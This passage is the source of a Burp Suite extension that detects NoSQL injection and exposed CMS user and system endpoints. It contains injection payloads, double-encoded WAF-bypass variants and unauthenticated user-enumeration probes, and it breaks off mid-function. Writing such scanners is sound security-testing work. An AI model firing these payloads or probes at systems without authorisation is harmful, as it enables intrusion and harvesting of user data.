# -*- coding: utf-8 -*-
# ==============================================================================
# ZR7 NoSQLi & Modern CMS Active/Passive Scanner for Burp Suite Pro (v2.0)
# Author: DeZsec // ZR-7 (flysand-ZR-7)
#
# Supports:
#   1. Native "Do active scan" & "Do passive scan" integration (IScannerCheck)
#   2. Right-Click Context Menu: "ZR7 Scanner -> Active Scan Request (NoSQLi + CMS)"
#   3. Dedicated "ZR7 NoSQLi & CMS" UI Tab with Live Verified Findings Table
#   4. 4-Step Mathematical Proof Engine ("YES, 100% VULNERABLE") using
#      Baseline == TrueOperator ($eq / $regex / 1==1) != FalseOperator ($ne / 1==2)
#   5. Raw, Single URL-Encoded, Double URL-Encoded, and JSON Object Payloads
#   6. Multi-DB (MongoDB, CouchDB, Elasticsearch, Redis, DynamoDB, PostgREST)
#      + Modern & Classic CMS (Strapi, Directus, PayloadCMS, WordPress/WPGraphQL,
#        Drupal JSON:API, Ghost, Joomla)
# ==============================================================================

from burp import IBurpExtender
from burp import IScannerCheck
from burp import IScanIssue
from burp import IContextMenuFactory
from burp import ITab
from burp import IMessageEditorController

from java.awt import BorderLayout, Color, Font, Dimension, FlowLayout, GridLayout
from javax.swing import (
    JPanel, JTable, JScrollPane, JSplitPane, JTabbedPane, JLabel,
    JButton, JCheckBox, BorderFactory, SwingUtilities
)
from javax.swing.table import AbstractTableModel
from java.util import ArrayList
from java.net import URL
import threading
import urllib
import json
import re
import time


class BurpExtender(IBurpExtender, IScannerCheck, IContextMenuFactory, ITab, IMessageEditorController):

    EXTENSION_NAME = "ZR7 NoSQLi & CMS Scanner v2.0"

    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        callbacks.setExtensionName(self.EXTENSION_NAME)

        self._findings = ArrayList()
        self._lock = threading.Lock()
        self._scanned_hosts_cms = set()
        self._stats = {"requests_scanned": 0, "confirmed_high": 0, "medium_low": 0, "probes_sent": 0}

        # Build Swing UI Tab
        self._init_ui()
        callbacks.addSuiteTab(self)

        # Register as Official Burp Active & Passive Scanner Check (triggered on "Do active scan")
        callbacks.registerScannerCheck(self)

        # Register Right-Click Context Menu in Target / Proxy / Repeater
        callbacks.registerContextMenuFactory(self)

        self._log("[+] ZR7 NoSQLi & CMS Scanner v2.0 loaded successfully.")
        self._log("[+] Ready: Right-click any request -> 'Do active scan' OR 'Extensions -> ZR7 NoSQLi & CMS Scanner'.")

    def _log(self, msg):
        try:
            print(msg)
        except Exception:
            pass

    # ==========================================================================
    # UI TAB IMPLEMENTATION (ITab + IMessageEditorController)
    # ==========================================================================
    def _init_ui(self):
        self._main_panel = JPanel(BorderLayout())

        # Top Control & Telemetry Banner
        top_bar = JPanel(BorderLayout())
        top_bar.setBorder(BorderFactory.createEmptyBorder(8, 12, 8, 12))

        title_lbl = JLabel("ZR7 // NoSQLi & Modern CMS Differential Proof Scanner v2.0")
        title_lbl.setFont(Font("Monospaced", Font.BOLD, 15))
        top_bar.add(title_lbl, BorderLayout.WEST)

        controls = JPanel(FlowLayout(FlowLayout.RIGHT))
        self._chk_raw = JCheckBox("Raw Payloads", True)
        self._chk_single = JCheckBox("URL-Encoded", True)
        self._chk_double = JCheckBox("Double-Encoded (WAF Bypass)", True)
        self._chk_json = JCheckBox("JSON Object Injection", True)
        self._chk_cms = JCheckBox("CMS Active Checks", True)

        clear_btn = JButton("Clear Findings", actionPerformed=self._on_clear)
        controls.add(self._chk_raw)
        controls.add(self._chk_single)
        controls.add(self._chk_double)
        controls.add(self._chk_json)
        controls.add(self._chk_cms)
        controls.add(clear_btn)
        top_bar.add(controls, BorderLayout.EAST)

        self._status_lbl = JLabel("Status: Idle — Select any request and click 'Do active scan' or use the right-click menu.")
        self._status_lbl.setFont(Font("Monospaced", Font.PLAIN, 12))
        self._status_lbl.setBorder(BorderFactory.createEmptyBorder(4, 12, 6, 12))

        header_panel = JPanel(BorderLayout())
        header_panel.add(top_bar, BorderLayout.NORTH)
        header_panel.add(self._status_lbl, BorderLayout.SOUTH)
        self._main_panel.add(header_panel, BorderLayout.NORTH)

        # Findings Table
        self._table_model = FindingsTableModel(self._findings)
        self._table = FindingsTable(self._table_model, self)
        table_scroll = JScrollPane(self._table)

        # Request / Response Proof Viewers
        self._req_viewer = self._callbacks.createMessageEditor(self, False)
        self._resp_viewer = self._callbacks.createMessageEditor(self, False)
        self._false_req_viewer = self._callbacks.createMessageEditor(self, False)
        self._false_resp_viewer = self._callbacks.createMessageEditor(self, False)

        bottom_tabs = JTabbedPane()
        bottom_tabs.addTab("1. Vulnerable / True-Proof Request", self._req_viewer.getComponent())
        bottom_tabs.addTab("2. Vulnerable / True-Proof Response", self._resp_viewer.getComponent())
        bottom_tabs.addTab("3. Differential False-Proof Request", self._false_req_viewer.getComponent())
        bottom_tabs.addTab("4. Differential False-Proof Response", self._false_resp_viewer.getComponent())

        split_pane = JSplitPane(JSplitPane.VERTICAL_SPLIT, table_scroll, bottom_tabs)
        split_pane.setDividerLocation(280)
        self._main_panel.add(split_pane, BorderLayout.CENTER)
        self._currently_displayed = None

    def _on_clear(self, event):
        with self._lock:
            self._findings.clear()
            self._table_model.fireTableDataChanged()
        self._update_status("Cleared findings list.")

    def _update_status(self, text):
        def _run():
            self._status_lbl.setText("Status: %s | Requests Scanned: %d | Confirmed YES Vulnerable: %d | Probes Sent: %d" % (
                text, self._stats["requests_scanned"], self._stats["confirmed_high"], self._stats["probes_sent"]
            ))
        SwingUtilities.invokeLater(_run)

    def getTabCaption(self):
        return "ZR7 NoSQLi & CMS"

    def getUiComponent(self):
        return self._main_panel

    def getHttpService(self):
        return self._currently_displayed.getHttpService() if self._currently_displayed else None

    def getRequest(self):
        return self._currently_displayed.getRequest() if self._currently_displayed else None

    def getResponse(self):
        return self._currently_displayed.getResponse() if self._currently_displayed else None

    # ==========================================================================
    # RIGHT-CLICK CONTEXT MENU (IContextMenuFactory)
    # ==========================================================================
    def createMenuItems(self, invocation):
        from javax.swing import JMenuItem
        messages = invocation.getSelectedMessages()
        if not messages:
            return None

        def _trigger_scan(event):
            for msg in messages:
                t = threading.Thread(target=self._manual_full_scan, args=(msg,))
                t.setDaemon(True)
                t.start()

        item = JMenuItem("ZR7 Scanner: Active Scan Request(s) for NoSQLi & CMS (%d selected)" % len(messages),
                         actionPerformed=_trigger_scan)
        menu = ArrayList()
        menu.add(item)
        return menu

    def _manual_full_scan(self, baseRequestResponse):
        try:
            self._stats["requests_scanned"] += 1
            self._update_status("Running full active scan on selected request...")
            issues = []
            p_issues = self.doPassiveScan(baseRequestResponse)
            if p_issues:
                issues.extend(p_issues)
            a_issues = self._scan_entire_request(baseRequestResponse)
            if a_issues:
                issues.extend(a_issues)
            for iss in issues:
                try:
                    self._callbacks.addScanIssue(iss)
                except Exception:
                    pass
            self._update_status("Scan finished (%d issue(s) confirmed)." % len(issues))
        except Exception as e:
            self._log("[!] Error in manual scan: " + str(e))

    # ==========================================================================
    # ERROR SIGNATURES & CMS RULES
    # ==========================================================================
    ERROR_SIGNATURES = {
        "MongoDB / Mongoose": [
            "MongoError", "MongoServerError", "CastError: Cast to", "BSONTypeError",
            "unknown top level operator", "unknown operator:", "BadValue",
            "$where is not allowed", "Can't canonicalize query", "ReferenceError:",
            "SyntaxError: Unexpected token"
        ],
        "CouchDB / Mango": [
            "invalid_operator", "no_usable_index", "mango_error"
        ],
        "Elasticsearch / OpenSearch": [
            "SearchPhaseExecutionException", "query_shard_exception",
            "parsing_exception", "ElasticsearchStatusException"
        ],
        "Redis": [
            "WRONGTYPE Operation against a key", "ERR syntax error", "ReplyError:"
        ],
        "AWS DynamoDB": [
            "AmazonDynamoDBException", "ExpressionAttributeValues", "KeyConditionExpression"
        ],
        "Headless CMS ORM (Strapi/Directus/Payload/Prisma)": [
            "InvalidFilterException", "KnexTimeoutError", "SequelizeDatabaseError",
            "PrismaClientValidationError", "PrismaClientKnownRequestError"
        ]
    }

    # ==========================================================================
    # PASSIVE SCANNER (IScannerCheck.doPassiveScan)
    # ==========================================================================
    def doPassiveScan(self, baseRequestResponse):
        issues = ArrayList()
        resp_bytes = baseRequestResponse.getResponse()
        if not resp_bytes:
            return issues

        req_info = self._helpers.analyzeRequest(baseRequestResponse)
        resp_info = self._helpers.analyzeResponse(resp_bytes)
        url = req_info.getUrl()
        body_offset = resp_info.getBodyOffset()
        body_str = self._helpers.bytesToString(resp_bytes[body_offset:])
        headers_str = "\n".join([str(h) for h in resp_info.getHeaders()]).lower()

        # 1. Check for passive NoSQL / ORM database error leakage
        for engine, sigs in self.ERROR_SIGNATURES.items():
            for sig in sigs:
                if sig in body_str:
                    issue = self._record_finding(
                        baseRequestResponse, baseRequestResponse, None,
                        "Low", "Firm", engine,
                        "NoSQL / CMS Database Error Disclosure (%s)" % engine,
                        url, "Response Body", "Passive",
                        "VERIFIED ERROR LEAK: Found signature '%s'" % sig,
                        "The application leaked internal database/ORM exception details ('%s'), indicating backend %s usage." % (sig, engine),
                        "Disable verbose database stack traces and sanitize user-supplied query structures."
                    )
                    issues.add(issue)
                    break

        # 2. Passive CMS Fingerprinting (Strapi, Directus, PayloadCMS, WordPress, Drupal, Ghost, Supabase)
        cms_Checks = [
            ("Strapi Headless CMS", ["x-powered-by: strapi", "\"strapiversion\"", "/api/users-permissions/"]),
            ("Directus Headless CMS", ["x-powered-by: directus", "\"directus\""]),
            ("PayloadCMS", ["payload-token", "\"canaccessadmin\""]),
            ("WordPress / WPGraphQL", ["/wp-content/", "/wp-json/", "x-pingback"]),
            ("Drupal JSON:API", ["x-drupal-cache", "x-generator: drupal", "/jsonapi/"]),
            ("Ghost CMS", ["ghost-access-control", "/ghost/api/"]),
            ("Supabase / PostgREST", ["sb-gateway-version", "postgrest"])
        ]
        combined_lower = headers_str + "\n" + body_str[:4000].lower()
        for cms_name, markers in cms_Checks:
            for m in markers:
                if m in combined_lower:
                    host_key = "%s:%s" % (url.getHost(), cms_name)
                    if host_key not in self._scanned_hosts_cms:
                        self._scanned_hosts_cms.add(host_key)
                        issue = self._record_finding(
                            baseRequestResponse, baseRequestResponse, None,
                            "Information", "Certain", cms_name,
                            "CMS / Backend Technology Fingerprinted: %s" % cms_name,
                            url, "HTTP Header / Body", "Passive",
                            "Matched fingerprint: '%s'" % m,
                            "Target host was fingerprinted as running %s (matched indicator: '%s'). Active scan will audit its filter operators and exposed endpoints." % (cms_name, m),
                            "Review public CMS API permissions, filter operators, and enumeration endpoints."
                        )
                        issues.add(issue)
                    break

        return issues

    # ==========================================================================
    # ACTIVE SCANNER (IScannerCheck.doActiveScan — Called on 'Do active scan')
    # ==========================================================================
    def doActiveScan(self, baseRequestResponse, insertionPoint):
        self._stats["requests_scanned"] += 1
        issues = ArrayList()

        try:
            req_info = self._helpers.analyzeRequest(baseRequestResponse)
            url = req_info.getUrl()
            param_name = insertionPoint.getInsertionPointName()
            base_val = insertionPoint.getBaseValue() or "1"

            self._update_status("Auditing parameter '%s' on %s" % (param_name, url.getPath()))

            # 1. Test Insertion Point with String / Boolean / Error Differential Probes (Raw, URL-Encoded, Double-Encoded)
            ip_issues = self._audit_insertion_point(baseRequestResponse, insertionPoint, url, param_name, base_val)
            for i in ip_issues:
                issues.add(i)

            # 2. Once per request, also run URL/Form Bracket Operator Pairs ($eq vs $ne) + JSON Object Injection + CMS Active Checks
            req_hash = "%s:%s:%s" % (req_info.getMethod(), url.getHost(), url.getPath())
            if req_hash not in self._scanned_hosts_cms:
                self._scanned_hosts_cms.add(req_hash)
                extra_issues = self._scan_entire_request(baseRequestResponse)
                for i in extra_issues:
                    issues.add(i)

        except Exception as e:
            self._log("[!] ActiveScan exception: " + str(e))

        self._update_status("Active scan complete.")
        return issues

    def consolidateDuplicateIssues(self, existingIssue, newIssue):
        if existingIssue.getIssueName() == newIssue.getIssueName() and existingIssue.getUrl() == newIssue.getUrl():
            return -1
        return 0

    # ==========================================================================
    # CORE DIFFERENTIAL PROOF ENGINE ("YES, 100% VULNERABLE")
    # ==========================================================================
    def _audit_insertion_point(self, baseRR, insertionPoint, url, param_name, base_val):
        found = []
        base_resp = baseRR.getResponse()
        if not base_resp:
            return found
        base_status, base_body, base_len = self._parse_resp(base_resp)

        # Build Boolean Differential Pairs across Raw, Single URL-Encoded, and Double URL-Encoded
        pairs = []
        if self._chk_raw.isSelected():
            pairs.extend([
                ("Raw String Quote/Escaped Pair", "Raw", base_val + "\\'", base_val + "'"),
                ("Raw JS/Where Boolean ('1'=='1 vs '1'=='2)", "Raw", base_val + "' && '1'=='1", base_val + "' && '1'=='2"),
                ("Raw Double-Quote JS Boolean (\"1\"==\"1 vs \"1\"==\"2)", "Raw", base_val + "\" && \"1\"==\"1", base_val + "\" && \"1\"==\"2"),
                ("Raw OR True vs AND False", "Raw", base_val + "' || '1'=='1", base_val + "' && '1'=='2"),
            ])
        if self._chk_single.isSelected():
            pairs.extend([
                ("Single-Encoded JS Boolean (%27%20%26%26...)", "Single URL-Encoded",
                 base_val + "%27%20%26%26%20%271%27%3D%3D%271",
                 base_val + "%27%20%26%26%20%271%27%3D%3D%272"),
                ("Single-Encoded Null-Byte Truncation (%00)", "Single URL-Encoded",
                 base_val + "%00",
                 base_val + "%27%22%60%5C"),
            ])
        if self._chk_double.isSelected():
            pairs.extend([
                ("Double-Encoded WAF Bypass JS Boolean (%2527...)", "Double URL-Encoded",
                 base_val + "%2527%2520%2526%2526%2520%25271%2527%253D%253D%25271",
                 base_val + "%2527%2520%2526%2526%2520%25271%2527%253D%253D%25272"),
            ])

        for label, enc_mode, true_payload, false_payload in pairs:
            true_rr = self._send_insertion_probe(baseRR, insertionPoint, true_payload)
            false_rr = self._send_insertion_probe(baseRR, insertionPoint, false_payload)
            if not true_rr or not false_rr or not true_rr.getResponse() or not false_rr.getResponse():
                continue

            t_status, t_body, t_len = self._parse_resp(true_rr.getResponse())
            f_status, f_body, f_len = self._parse_resp(false_rr.getResponse())

            # Check 1: Did either probe trigger a definitive NoSQL/CMS Error Signature not in baseline?
            err_engine, err_sig = self._find_new_error(base_body, f_body + "\n" + t_body)
            if err_engine:
                iss = self._record_finding(
                    baseRR, false_rr, true_rr,
                    "High", "Certain", err_engine,
                    "YES VULNERABLE: Error-Based NoSQL Injection (%s)" % err_engine,
                    url, param_name, enc_mode,
                    "YES - 100%% CONFIRMED (Error Signature: %s)" % err_sig,
                    "Injecting '%s' into parameter '%s' (%s) triggered backend %s database error signature '%s'." % (
                        false_payload, param_name, enc_mode, err_engine, err_sig),
                    "Use parameterized queries / strict schema type validation (e.g. Mongoose schema casting or input string sanitization)."
                )
                found.append(iss)
                return found

            # Check 2: Mathematical Differential Proof (Baseline == True != False)
            if self._is_differential_match(base_status, base_body, t_status, t_body, f_status, f_body):
                # Re-verify once more to eliminate transient dynamic page changes!
                verify_true_rr = self._send_insertion_probe(baseRR, insertionPoint, true_payload)
                if verify_true_rr and verify_true_rr.getResponse():
                    vt_status, vt_body, _ = self._parse_resp(verify_true_rr.getResponse())
                    if self._is_differential_match(base_status, base_body, vt_status, vt_body, f_status, f_body):
                        iss = self._record_finding(
                            baseRR, true_rr, false_rr,
                            "High", "Certain", "NoSQL / JS Filter Engine",
                            "YES VULNERABLE: Differential NoSQL Injection [%s]" % label,
                            url, param_name, enc_mode,
                            "YES - 100%% VERIFIED (Base:%d/%dB == True:%d/%dB != False:%d/%dB)" % (
                                base_status, base_len, t_status, t_len, f_status, f_len),
                            "Parameter '%s' evaluated NoSQL/JavaScript boolean condition '%s' (TRUE) identically to the baseline response (%d, %d bytes), while its logical opposite '%s' (FALSE) returned a distinct response (%d, %d bytes). Verified with a second confirmation request." % (
                                param_name, true_payload, t_status, t_len, false_payload, f_status, f_len),
                            "Disallow user input inside $where / server-side JS expressions and enforce strict scalar string validation."
                        )
                        found.append(iss)
                        return found

        return found

    def _scan_entire_request(self, baseRR):
        found = []
        req_info = self._helpers.analyzeRequest(baseRR)
        url = req_info.getUrl()
        base_resp = baseRR.getResponse()
        if not base_resp:
            return found
        base_status, base_body, base_len = self._parse_resp(base_resp)

        # ----------------------------------------------------------------------
        # A. URL & FORM PARAMETER OPERATOR BRACKET INJECTION ($eq vs $ne, $regex)
        #    Tests Raw [$eq], Single-Encoded %5B%24eq%5D, and Double-Encoded %255B%2524eq%255D
        # ----------------------------------------------------------------------
        params = req_info.getParameters()
        for p in params:
            p_type = p.getType()
            # 0 = PARAM_URL, 1 = PARAM_BODY
            if p_type not in (0, 1):
                continue
            p_name = p.getName()
            p_val = p.getValue() or "1"

            bracket_tests = []
            if self._chk_raw.isSelected():
                bracket_tests.append(("MongoDB/CMS Bracket Operator [$eq] vs [$ne] (Raw)", "Raw",
                                      p_name + "[$eq]", p_val, p_name + "[$ne]", p_val))
            if self._chk_single.isSelected():
                bracket_tests.extend([
                    ("MongoDB/Strapi Operator %5B%24eq%5D vs %5B%24ne%5D (Single-Encoded)", "Single URL-Encoded",
                     p_name + "%5B%24eq%5D", p_val, p_name + "%5B%24ne%5D", p_val),
                    ("MongoDB Regex Mirror %5B%24regex%5D Match vs Impossible", "Single URL-Encoded",
                     p_name + "%5B%24regex%5D", "^" + p_val + "$", p_name + "%5B%24regex%5D", "^%5Cb$"),
                    ("Directus CMS Operator [_eq] vs [_neq]", "Single URL-Encoded",
                     p_name + "%5B_eq%5D", p_val, p_name + "%5B_neq%5D", p_val),
                    ("PayloadCMS Operator [equals] vs [not_equals]", "Single URL-Encoded",
                     p_name + "%5Bequals%5D", p_val, p_name + "%5Bnot_equals%5D", p_val),
                ])
            if self._chk_double.isSelected():
                bracket_tests.append(("MongoDB/CMS Operator %255B%2524eq%255D vs %255B%2524ne%255D (Double-Encoded WAF Bypass)", "Double URL-Encoded",
                                      p_name + "%255B%2524eq%255D", p_val, p_name + "%255B%2524ne%255D", p_val))

            for label, enc_mode, t_key, t_val, f_key, f_val in bracket_tests:
                true_rr = self._send_replaced_param(baseRR, p, t_key, t_val)
                false_rr = self._send_replaced_param(baseRR, p, f_key, f_val)
                if not true_rr or not false_rr or not true_rr.getResponse() or not false_rr.getResponse():
                    continue

                t_status, t_body, t_len = self._parse_resp(true_rr.getResponse())
                f_status, f_body, f_len = self._parse_resp(false_rr.getResponse())

                err_engine, err_sig = self._find_new_error(base_body, f_body + "\n" + t_body)
                if err_engine:
                    iss = self._record_finding(
                        baseRR, false_rr, true_rr,
                        "High", "Certain", err_engine,
                        "YES VULNERABLE: Operator Error NoSQLi on '%s' (%s)" % (p_name, err_engine),
                        url, p_name, enc_mode,
                        "YES - 100%% CONFIRMED (Error: %s)" % err_sig,
                        "Replacing parameter '%s' with '%s=%s' triggered backend %s error signature '%s'." % (
                            p_name, f_key, f_val, err_engine, err_sig),
                        "Reject nested object/bracket query parameters in URL and form-urlencoded parsers (e.g. configure Express extended:false or sanitize with express-mongo-sanitize)."
                    )
                    found.append(iss)
                    break

                if self._is_differential_match(base_status, base_body, t_status, t_body, f_status, f_body):
                    # Second verification pass
                    v_rr = self._send_replaced_param(baseRR, p, t_key, t_val)
                    if v_rr and v_rr.getResponse():
                        vt_status, vt_body, _ = self._parse_resp(v_rr.getResponse())
                        if self._is_differential_match(base_status, base_body, vt_status, vt_body, f_status, f_body):
                            iss = self._record_finding(
                                baseRR, true_rr, false_rr,
                                "High", "Certain", "MongoDB / Headless CMS Filter",
                                "YES VULNERABLE: NoSQL Operator Injection [%s]" % label,
                                url, p_name, enc_mode,
                                "YES - 100%% VERIFIED (Base:%d/%dB == True($eq):%d/%dB != False($ne):%d/%dB)" % (
                                    base_status, base_len, t_status, t_len, f_status, f_len),
                                "The server parsed and executed the operator '%s=%s' (returning the exact same %d-byte response as '%s=%s'), whereas the opposite operator '%s=%s' returned %d (%d bytes)." % (
                                    t_key, t_val, t_len, p_name, p_val, f_key, f_val, f_status, f_len),
                                "Enforce strict primitive string/number type checking on all input parameters and strip '$' and bracket operators before database queries."
                            )
                            found.append(iss)
                            break

        # ----------------------------------------------------------------------
        # B. JSON BODY OPERATOR OBJECT INJECTION ({"field": {"$eq": val}} vs {"$ne": val})
        # ----------------------------------------------------------------------
        if self._chk_json.isSelected():
            json_issues = self._audit_json_body(baseRR, req_info, url, base_status, base_body, base_len)
            found.extend(json_issues)

        # ----------------------------------------------------------------------
        # C. MODERN & CLASSIC CMS ACTIVE ENDPOINT & FILTER AUDITING
        # ----------------------------------------------------------------------
        if self._chk_cms.isSelected():
            cms_issues = self._audit_cms_endpoints(baseRR, req_info, url)
            found.extend(cms_issues)

        return found

    def _audit_json_body(self, baseRR, req_info, url, base_status, base_body, base_len):
        found = []
        raw_req = baseRR.getRequest()
        body_offset = req_info.getBodyOffset()
        body_str = self._helpers.bytesToString(raw_req[body_offset:]).strip()
        if not (body_str.startswith("{") and body_str.endswith("}")):
            return found

        try:
            parsed = json.loads(body_str)
        except Exception:
            return found

        if not isinstance(parsed, dict):
            return found

        headers = req_info.getHeaders()
        for key, orig_val in parsed.items():
            if not isinstance(orig_val, (basestring, int, float, bool)):
                continue

            # Pair 1: {"$eq": orig_val} (TRUE) vs {"$ne": orig_val} (FALSE)
            true_obj = dict(parsed)
            true_obj[key] = {"$eq": orig_val}
            false_obj = dict(parsed)
            false_obj[key] = {"$ne": orig_val}

            true_rr = self._send_raw_body(baseRR, headers, json.dumps(true_obj))
            false_rr = self._send_raw_body(baseRR, headers, json.dumps(false_obj))
            if not true_rr or not false_rr or not true_rr.getResponse() or not false_rr.getResponse():
                continue

            t_status, t_body, t_len = self._parse_resp(true_rr.getResponse())
            f_status, f_body, f_len = self._parse_resp(false_rr.getResponse())

            err_engine, err_sig = self._find_new_error(base_body, f_body + "\n" + t_body)
            if err_engine:
                iss = self._record_finding(
                    baseRR, false_rr, true_rr,
                    "High", "Certain", err_engine,
                    "YES VULNERABLE: JSON Operator Error NoSQLi on '%s' (%s)" % (key, err_engine),
                    url, "JSON:" + key, "JSON Object",
                    "YES - 100%% CONFIRMED (Error: %s)" % err_sig,
                    "Injecting JSON operator object into key '%s' triggered backend %s error '%s'." % (key, err_engine, err_sig),
                    "Validate that JSON fields are primitive scalars (typeof field === 'string') before passing to MongoDB/NoSQL queries."
                )
                found.append(iss)
                continue

            if self._is_differential_match(base_status, base_body, t_status, t_body, f_status, f_body):
                iss = self._record_finding(
                    baseRR, true_rr, false_rr,
                    "High", "Certain", "MongoDB / JSON NoSQL",
                    "YES VULNERABLE: JSON Object Operator NoSQL Injection on '%s'" % key,
                    url, "JSON:" + key, "JSON Object ($eq vs $ne)",
                    "YES - 100%% VERIFIED (Base:%d/%dB == $eq:%d/%dB != $ne:%d/%dB)" % (
                        base_status, base_len, t_status, t_len, f_status, f_len),
                    "JSON key '%s' accepted a nested MongoDB operator object {\"$eq\": %s} and returned the exact baseline response (%d, %d bytes), while {\"$ne\": %s} returned a distinct response (%d, %d bytes)." % (
                        key, json.dumps(orig_val), t_status, t_len, json.dumps(orig_val), f_status, f_len),
                    "Enforce strict JSON schema validation (reject nested objects where strings/numbers are expected) and sanitize keys starting with '$'."
                )
                found.append(iss)
                continue

            # Pair 2: Valid Operator {"$exists": True} vs Invalid Operator {"$zr7invalid": True} (2025 SensePost Error/Status Differential)
            valid_op_obj = dict(parsed)
            valid_op_obj[key] = {"$exists": True}
            invalid_op_obj = dict(parsed)
            invalid_op_obj[key] = {"$zr7invalid": True}

            v_rr = self._send_raw_body(baseRR, headers, json.dumps(valid_op_obj))
            inv_rr = self._send_raw_body(baseRR, headers, json.dumps(invalid_op_obj))
            if v_rr and inv_rr and v_rr.getResponse() and inv_rr.getResponse():
                v_status, v_body, v_len = self._parse_resp(v_rr.getResponse())
                inv_status, inv_body, inv_len = self._parse_resp(inv_rr.getResponse())
                err_engine2, err_sig2 = self._find_new_error(base_body, inv_body)
                if err_engine2 or (v_status < 400 and inv_status >= 400 and v_status != inv_status):
                    iss = self._record_finding(
                        baseRR, v_rr, inv_rr,
                        "High", "Firm", err_engine2 or "MongoDB / NoSQL",
                        "YES VULNERABLE: JSON Valid vs Invalid Operator Differential on '%s'" % key,
                        url, "JSON:" + key, "JSON Operator Differential ($exists vs $zr7invalid)",
                        "YES - VERIFIED ($exists -> HTTP %d vs $zr7invalid -> HTTP %d %s)" % (v_status, inv_status, err_sig2 or ""),
                        "JSON field '%s' accepted valid NoSQL operator {\"$exists\": true} (HTTP %d), but rejected unknown operator {\"$zr7invalid\": true} (HTTP %d), proving the backend database parses '$' operators." % (
                            key, v_status, inv_status),
                        "Strip '$' operators and enforce strict scalar schema validation on all JSON inputs."
                    )
                    found.append(iss)

        return found

    def _audit_cms_endpoints(self, baseRR, req_info, url):
        found = []
        service = baseRR.getHttpService()
        cms_probes = [
            ("Strapi Headless CMS", "/api/users", ["\"username\"", "\"email\"", "\"provider\""], "High",
             "Strapi CMS Unauthenticated User Enumeration (/api/users)"),
            ("Directus Headless CMS", "/users", ["\"data\"", "\"email\"", "\"role\""], "High",
             "Directus CMS Unauthenticated User Directory Exposed (/users)"),
            ("Directus Headless CMS", "/server/info", ["\"project\"", "\"directus\""], "Low",
             "Directus CMS Server Configuration Exposed (/server/info)"),
            ("PayloadCMS", "/api/access", ["\"collections\"", "\"canAccessAdmin\""], "Low",
             "PayloadCMS Access Control Matrix Exposed (/api/access)"),
            ("WordPress REST API", "/wp-json/wp/v2/users", ["\"slug\"", "\"avatar_urls\""], "Medium",
             "WordPress REST API User Enumeration (/wp-json/wp/v2/users)"),
            ("Drupal JSON:API", "/jsonapi/user/user", ["\"drupal_internal__uid\"", "\"display_name\""], "Medium",
             "Drupal JSON:API User Collection Exposed (/jsonapi/user/user)"),
            ("CouchDB", "/_all_dbs", ["\"_users\""], "High",
             "CouchDB System Databases Exposed (/_all_dbs)"),
        ]

        for cms_name, path, markers, severity, title in cms_probes:
            try:
                target_url = URL(url.getProtocol(), url.getHost(), url.getPort(), path)
                req_bytes = self._helpers.buildHttpRequest(target_url)
                self._stats["probes_sent"] += 1
                probe_rr = self._callbacks.makeHttpRequest(service, req_bytes)
                if not probe_rr or not probe_rr.getResponse():
                    continue
                status, body, length = self._parse_resp(probe_rr.getResponse())
                if status == 200 and all(m in body for m in markers):
                    iss = self._record_finding(
                        baseRR, probe_rr, None,
                        severity, "Certain", cms_name,
                        "YES VULNERABLE: " + title,
                        target_url, path, "CMS Endpoint Audit",
                        "YES - 100%% CONFIRMED (HTTP 200 | Matched: %s)" % ", ".join(markers),
                        "The %s endpoint '%s' is publicly accessible without authentication and returned sensitive records matching %s." % (
                            cms_name, path, ", ".join(markers)),
                        "Restrict public read permissions on %s user/system endpoints in production." % cms_name
                    )
                    found.append(iss)
            except Exception:
                pass

        return found

    # ==========================================================================
    # HTTP & SIMILARITY HELPERS
    # ==========================================================================
    def _send_insertion_probe(self, baseRR, insertionPoint, payload_str):
        try:
            req_bytes = insertionPoint.buildRequest(self._helpers.stringToBytes(payload_str))
            self._stats["probes_sent"] += 1
            return self._callbacks.makeHttpRequest(baseRR.getHttpService(), req_bytes)
        except Exception:
            return None

    def _send_replaced_param(self, baseRR, old_param, new_name, new_val):
        try:
            raw_req = baseRR.getRequest()
            # Replace directly in raw request bytes using parameter name/value offsets so raw/encoded brackets are preserved!
            name_start = old_param.getNameStart()
            val_end = old_param.getValueEnd()
            prefix = self._helpers.bytesToString(raw_req[:name_start])
            suffix = self._helpers.bytesToString(raw_req[val_end:])
            mutated = prefix + new_name + "=" + new_val + suffix
            self._stats["probes_sent"] += 1
            return self._callbacks.makeHttpRequest(baseRR.getHttpService(), self._helpers.stringToBytes(mutated))
        except Exception:
            return None

    def _send_raw_body(self, baseRR, headers, new_body_str):
        try:
            req_bytes = self._helpers.buildHttpMessage(headers, self._helpers.stringToBytes(new_body_str))
            self._stats["probes_sent"] += 1
            return self._callbacks.makeHttpRequest(baseRR.getHttpService(), req_bytes)
        except Exception:
            return None

    def _parse_resp(self, resp_bytes):
        info = self._helpers.analyzeResponse(resp_bytes)
        status = info.getStatusCode()
        offset = info.getBodyOffset()
        body = self._helpers.bytesToString(resp_bytes[offset:])
        return status, body, len(body)

    def _find_new_error(self, base_body, test_body):
        for engine, sigs in self.ERROR_SIGNATURES.items():
            for sig in sigs:
                if sig in test_body and sig not in base_body:
                    return engine, sig
        return None, None

    def _is_differential_match(self, base_status, base_body, t_status, t_body, f_status, f_body):
        # Reject if baseline itself is a server error or empty
        if base_status >= 500 or len(base_body) == 0:
            return False
        # True response must match baseline HTTP status
        if t_status != base_status:
            return False

        # Case 1: True status == Baseline status (e.g. 200), while False status is different (e.g. 400/404/500)
        if f_status != base_status and self._similarity(base_body, t_body) >= 0.88:
            return True

        # Case 2: Same status code, but True body matches Baseline closely (>= 0.92) while False body differs significantly (<= 0.75)
        sim_true = self._similarity(base_body, t_body)
        sim_false = self._similarity(base_body, f_body)
        len_diff = abs(len(t_body) - len(f_body))

        if sim_true >= 0.92 and sim_false <= 0.75 and len_diff >= 25:
            return True
        return False

    def _similarity(self, a, b):
        if a == b:
            return 1.0
        la, lb = len(a), len(b)
        if la == 0 or lb == 0:
            return 0.0
        # Fast length + token overlap similarity
        len_ratio = float(min(la, lb)) / float(max(la, lb))
        if len_ratio < 0.65:
            return len_ratio
        words_a = set(a[:4000].split())
        words_b = set(b[:4000].split())
        if not words_a or not words_b:
            return len_ratio
        overlap = float(len(words_a.intersection(words_b))) / float(max(len(words_a), len(words_b)))
        return (len_ratio + overlap) / 2.0

    def _record_finding(self, baseRR, trueRR, falseRR, severity, confidence, engine, title, url, param, encoding, verdict, detail, remediation):
        if severity == "High":
            self._stats["confirmed_high"] += 1
        else:
            self._stats["medium_low"] += 1

        entry = FindingEntry(
            idx=self._findings.size() + 1,
            timestamp=time.strftime("%H:%M:%S"),
            verdict=verdict,
